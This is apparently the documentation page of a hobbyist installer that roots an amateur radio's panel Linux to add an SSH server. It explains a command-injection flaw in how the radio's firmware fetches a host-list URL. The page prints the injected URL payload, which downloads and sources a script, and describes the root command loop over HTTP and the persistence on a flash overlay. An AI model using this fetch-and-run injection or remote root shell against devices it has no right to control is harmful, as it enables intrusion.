# How it works

This page explains what the installer does to the radio in plain language,
and why each piece is needed. You do not need to read it to use the tool, but
it helps when something goes wrong.

## The short version

The radio's Linux panel runs a program called `ex5240-Head_main`, which starts
`ircddbgatewayd` as root. At startup the panel program downloads a small text
file from a URL stored in the radio's settings; it passes the URL to `curl`
without quoting it, and `ircddbgatewayd` also builds `wget -q -O <temp> <URL>`
and runs it through `/bin/sh -c` without quoting the URL. A URL that contains a
semicolon therefore runs extra shell commands as root.

The installer puts a temporary URL in the place of the radio's reflector hosts
URL. It points at a tiny HTTP server on your computer. When the radio
restarts, the panel program downloads from that URL, runs the extra commands
after the semicolon, and opens a root command channel back to your computer.
The installer uses that channel to install an SSH server and your public key
on the radio's persistent p19 partition. Then it puts the original URL back.

The panel program downloads the list once WLAN is up, as long as Menu 664 is
`Auto Update`. The installer sets both, and fills in D-STAR and USB settings
that hold nothing; see [Radio settings](configuration.md#radio-settings).

## The temporary URL and command injection

Each of the radio's six profiles (PM Off and PM1 to PM5) has two reflector hosts
URLs of up to 96 characters and a number that selects one of them. When the
radio starts, the main unit hands the panel the selected URL of the profile in
use. The installer replaces this one and leaves the others alone.

The radio's settings have places for the URLs of three other host lists too. The
main unit does not hand those to the panel, so a payload there does nothing.
This and the selection were tried with the main unit's firmware 1.02 and 1.03 in
the emulator, with URL 1 of PM Off and URL 2 of PM1 in use.

The payload is:

```text
'http://<laptop-ip>:<port>/x';wget -qO /tmp/p http://<laptop-ip>:<port>/p;. /tmp/p
```

The probe URL must start with `http://` or `https://` and is shell-quoted with
single quotes, and embedded apostrophes are escaped, so spaces, `&` and
apostrophes in a custom URL are safe. The payload must be printable ASCII and
at most 96 bytes including the quotes. The installer checks both before
writing. The default URL is local HTTP, so the radio needs no internet access
and no trusted TLS certificate. `--probe-url` replaces the first URL with a
short URL of your choice, for example an HTTPS URL, as long as the whole
payload still fits in 96 bytes.

When `ircddbgatewayd` starts, the shell runs:

1. The radio fetches `http://<laptop-ip>:<port>/x` (through `curl` in the
   panel program or `wget` in `ircddbgatewayd`). The laptop answers with a
   minimal valid XLX host file, so the download succeeds.
2. `wget -qO /tmp/p http://<laptop-ip>:<port>/p`. The laptop sends the command
   loop script.
3. `. /tmp/p`. The shell sources the script and runs the command loop.

The installer writes the payload over USB together with the settings, in one
programming session of about half a minute: it reads the radio's settings, saves
the original URL in its state, saves them as a backup, writes the changes and
reads them back. The radio does not receive meanwhile, and starts again
afterwards. When WLAN is on, a session of about a second turns it off before,
because the panel program can crash otherwise, and the long one turns it on
again. If the backup or the state cannot be saved, nothing is written.

## The root command channel

The `/p` script is a small loop that runs in a subshell with `umask 077` and a
private temporary directory. It does this:

1. Fetch the next command from `http://<laptop-ip>:<port>/cmd`.
2. If the whole command is `__quit__`, stop.
3. Run the command with `/bin/sh`, capture its output, and append an exit
   marker with the exit status.
4. Post the output and exit marker to `http://<laptop-ip>:<port>/out` with
   `--post-file` when the radio's `wget` supports it, or `--post-data`
   otherwise.
5. Repeat, up to 300 times.

The installer sends one command at a time and waits for the posted output. It
checks the exit marker and prints the output if a command fails. The loop is
bounded by iterations, not wall-clock time, so it cannot block
`ircddbgatewayd` forever if the installer dies, and the installer always sends
`__quit__`, including on error. The server keeps the last 1 MiB of `/out`,
which preserves the trailing exit marker for large output. The `--post-data`
fallback is limited by the shell argument size and drops NUL bytes.

The channel is a root shell over plain HTTP on your local network. It exists
only while the temporary URL is in the radio. The installer restores the
original URL when it is done, which ends the channel after the next restart.

## The p19 overlay

The radio's panel Linux keeps its root filesystem on flash partitions. The
partition named p19 is a 50 MiB ext4 partition mounted at `/mnt`. The `/etc`
directory is an overlay whose upper directory is `/mnt/upper` on p19. Files
written to `/etc` are stored on p19.

The v1.03 firmware updater writes several other partitions but does not write
p19. That makes p19 the place for anything that must survive a reboot and a
firmware update: the SSH server, its libraries, the authorized key, the
systemd unit and the WLAN drop-in.

The installer checks that `/etc` is an overlay with `upperdir=/mnt/upper`
before writing, and checks free space on p19. The bundle is about 2.65 MB and
p19 is 50 MiB.

## The panel profile guard

`/etc/profile` sources `/etc/profile.d/ex5240-head.sh` for every login shell.
The factory script starts `ex5240-Head_main` in the background. At boot the
serial console login starts the panel program; an interactive SSH login
sources the same script and starts a second instance. The second instance
competes for the panel hardware, prints its startup log to the SSH session, and
blocks panel key presses while the session is open.

The installer puts one line in front of the script:

```sh
if ps -ef | grep -q "[e]x5240-Head_main" || grep -q " /mnt ext4 " /proc/mounts; then return; fi
```

It ends the script while a panel program runs, and also after one has ended:
the panel program mounts p19 at `/mnt`, and the mount stays. At boot neither is
the case, and the script starts the panel program. Versions 0.1.1 and 0.2.0 put
a check around the launch line alone. A later install replaces it.

The guard preserves the rest of the script and the serial console logs. The
installer saves the original script on your computer first, and `uninstall`
takes the guard out again, in either form.

## The Dropbear bundle

Dropbear is a small SSH server. The installer embeds a tested Debian armhf
Dropbear 2022.83 runtime in the binary and writes it to `/etc/dropbear` on
p19:

| Path | Purpose |
| --- | --- |
| `/etc/dropbear/dropbear` | The SSH server |
| `/etc/dropbear/lib/` | `libcrypt.so.1`, `libtomcrypt`, `libtommath`, GMP, zlib, glibc and the ARM hard-float loader |
| `/etc/dropbear/home/.ssh/authorized_keys` | Root's authorized key |
| `/etc/dropbear/authorized_keys` | A copy for parity with the verified layout |
| `/etc/dropbear/dropbear_ed25519_host_key` | Generated on first start by `dropbear -R` (or the bundled key with `--host-key bundle`) |

The bundle carries its own libraries because the v1.03 root filesystem has no
Dropbear, no `libcrypt.so.1`, no `libtomcrypt` and no `libtommath`. The
systemd unit sets `LD_LIBRARY_PATH=/etc/dropbear/lib`, so Dropbear loads the
libraries from the bundle instead of the root filesystem. The installer
verifies the bundle hashes against the manifest and runs
`dropbear -V` and the loader's `--list` check before starting the server.

Root's home directory is changed in `/etc/passwd` from `/home/root` to
`/etc/dropbear/home`. The p19 passwd overrides the root filesystem passwd, so
the key path stays valid across firmware updates. The installer replaces only
the home field of the `root:` line and preserves every other line.

The installer also copies `/etc/shadow` to p19 if p19 does not have one yet.
The factory root password is empty and key login works without it. An
existing p19 shadow is left alone, so a password you set is preserved.

## The WLAN drop-in

systemd reads unit files before the panel program mounts p19 on `/etc`. A unit
that exists only on p19 is therefore not seen at boot. The panel program then
restarts `wpa_supplicant@wlan0.service` after mounting p19.

The installer writes
`/etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf` on p19:

```ini
[Service]
ExecStartPost=/bin/systemctl start dropbear.service
ExecStopPost=/bin/systemctl start dropbear.service
```

When the panel program restarts the WLAN service, systemd reads the drop-in
from p19 and starts `dropbear.service`, which systemd loads on demand from
p19. The live WLAN unit fails without its config, so `ExecStopPost` is the
path that starts Dropbear. Both paths are covered by tests.

The unit itself is `/etc/systemd/system/dropbear.service` on p19, with a
`multi-user.target.wants` symlink for parity. It runs Dropbear in the
foreground with `-R` (generate a host key if missing) on port 22 by default,
with `KillMode=process` so stopping or restarting the service does not kill
active SSH sessions.

With the default `--host-key generate`, the installer removes an existing
bundled host key before first start so `dropbear -R` creates a unique key; a
unique generated key is preserved across reinstalls. With `--host-key bundle`,
the installer overwrites the host key with the bundled key. The installer
prints the fingerprint and refreshes the dedicated `known_hosts` entry when
the key changes. A reinstall restarts Dropbear, so a changed port or host key
takes effect.

## The URL restore

After SSH works, the installer writes the original URL back in a second
programming session, to the profile and number that it was taken from. The radio
starts again. Normal XLX host updates then work again.

If the restore fails, the installer tries it once more, unless the radio has to
be turned off and on first. If the URL is still not back, the original stays in
the state file. SSH works all the same: the installer prints how to log in,
skips the reboot, says how to put the URL back, and exits with 1; see
[Recovery](recovery.md#restore-the-reflector-hosts-url).

`--keep-url` leaves the temporary URL in place on purpose, which is useful for
debugging; the radio will contact your computer whenever it downloads the list,
until you restore the URL.

An install can find the temporary URL of an earlier one in the radio. It then
keeps the original URL of the state file. When no state file knows the original,
the factory URL takes its place, and the installer says so.

The radio's shell can run a part of any URL with a sign such as `;`, `&` or a
space. The installer stores no such URL but its own. If the one in use is of
that kind, the install is blocked, because it could not be put back; store a
plain URL with `tmd750-repl` first.

## The whole sequence

```mermaid
sequenceDiagram
    participant U as User
    participant T as tmd750-linux
    participant R as Radio (main unit)
    participant P as Panel Linux (root)
    U->>T: tmd750-linux install
    T->>T: load or generate SSH key, start HTTP server, build payload
    T->>R: when WLAN is on: turn it off in a short session
    R-->>R: radio restarts
    T->>R: enter programming mode, turn WLAN on again, read settings and WLAN networks
    T->>T: plan changes, save backup and state
    T->>R: write settings and temporary URL, leave programming mode
    R-->>R: radio restarts
    P->>T: GET /x (XLX host file) and GET /p (command loop)
    T->>P: /cmd: install Dropbear bundle, key, passwd, unit, drop-in
    P-->>T: /out: command output and exit status
    T->>P: /cmd: start Dropbear, verify
    T->>P: ssh -i key root@radio: id, uname -a
    T->>P: /cmd: __quit__ (end command loop)
    T->>R: turn WLAN off in a short session
    R-->>R: radio restarts
    T->>R: enter programming mode, turn WLAN on again, restore original URL, leave it
    R-->>R: radio restarts
    T->>P: ssh: systemctl reboot, wait for SSH, verify
    T-->>U: key path, radio IP, ssh command, verification result
```

## What is written to the radio

| Item | Where | Restored or removed by |
| --- | --- | --- |
| D-STAR, WLAN and USB settings | Main unit settings; see [Radio settings](configuration.md#radio-settings) | Not restored; the first `before-install-*.d750` holds the earlier values |
| Temporary URL | Main unit settings, in the place of the reflector hosts URL in use | The installer at the end; `restore-url` or `uninstall` |
| Dropbear and libraries | `/etc/dropbear/` on p19 | `uninstall` removes `/etc/dropbear`, but not your own files in root's home there |
| Authorized keys | `/etc/dropbear/home/.ssh/authorized_keys` and `/etc/dropbear/authorized_keys` | `uninstall` removes `/etc/dropbear` |
| Host key | `/etc/dropbear/dropbear_ed25519_host_key`, generated on first start or the bundled key with `--host-key bundle` | `uninstall` removes `/etc/dropbear` |
| Root home | `/etc/passwd` on p19 | `uninstall` sets the one from before the first install, or `/home/root`; other changes in the file stay |
| Panel profile guard | `/etc/profile.d/ex5240-head.sh` on p19 | `uninstall` takes it out; other changes in the file stay |
| systemd unit and wants link | `/etc/systemd/system/dropbear.service` and `multi-user.target.wants/` | `uninstall` removes both |
| WLAN drop-in | `/etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf` | `uninstall` removes it |
| Library path | `/etc/ld.so.conf.d/armhf.conf` | `uninstall` removes it |
| Copies of `/etc/shadow` and `/etc/ld.so.cache` | p19, if absent there | `uninstall` removes those that the state records as added, and names the others |

On persistent storage, the installer writes p19 and these settings of the main
unit. It does not write a firmware image or any other flash partition; temporary
files live in `/tmp`. Before the first change on p19, it saves `/etc/passwd` and
the panel profile [on your computer](recovery.md#the-original-files).

## Failure behavior

- If anything blocks the install, the installer prints all blockers together
  and writes nothing.
- If the radio [stops answering](troubleshooting.md#the-radio-stops-answering)
  while its memory is read, nothing was written.
- If a step between the URL write and the first SSH login fails, the installer
  prints why, restores the original URL, keeps the state and backups, and exits
  with 1. If the URL cannot be restored, it prints what is left to do.
- If the radio does not contact the computer within 120 seconds (`--timeout`),
  that is such a failed step. The error lists
  [what to check](troubleshooting.md#the-radio-did-not-contact-the-laptop).
- Ctrl-C, `SIGTERM` and `SIGHUP` end every wait. A write to the radio's memory
  is finished first, and an install restores the original URL. The exit code is
  130, 143 or 129. A second signal ends the program at once; it then prints what
  is left to do.
- The state names the original URL and the files of an install before they are
  written, so `restore-url` and `uninstall` know what to do after an install
  that did not get to its end.
- A failed reboot verification is a warning. The exit code is 1, although SSH
  worked before the reboot.
- The private key is never overwritten. An existing key at the chosen path is
  used and its public key is installed.

### A second install

Running `install` again on the same radio replaces the bundle, key, unit and
drop-in and restarts Dropbear. It keeps the state's record of what was there
before the first install: the original URL, `/etc/passwd`, the panel profile and
the files that were added. Keep the first `.d750` backup.

The installer knows a radio by its WLAN MAC address. On another radio it moves
the state of the first one to a directory `radio-<MAC>` in the state directory,
says so, and begins a state of its own. Use the first one with `--state-dir`.

A radio can carry the edits of an install that the state does not record, for
example because the state file is gone. The installer then does not take its own
edit for the original. It records the panel profile without the guard. Root's
earlier home is not known, so it says that an uninstall will set the one of the
firmware, `/home/root`.

### How a restart is recognized

Before the reboot the installer notes which run of Dropbear answers: its process
ID, its start time and the kernel's boot ID. After the reboot it accepts only
another run, so a radio that has not gone down yet does not count, and neither
does a short loss of the network. The boot ID alone does not tell, because a
QuickBoot resume keeps it. The radio may restart on its own or stay off after
the long shutdown; if it stays off, press the power button when the microphone
LEDs turn off.
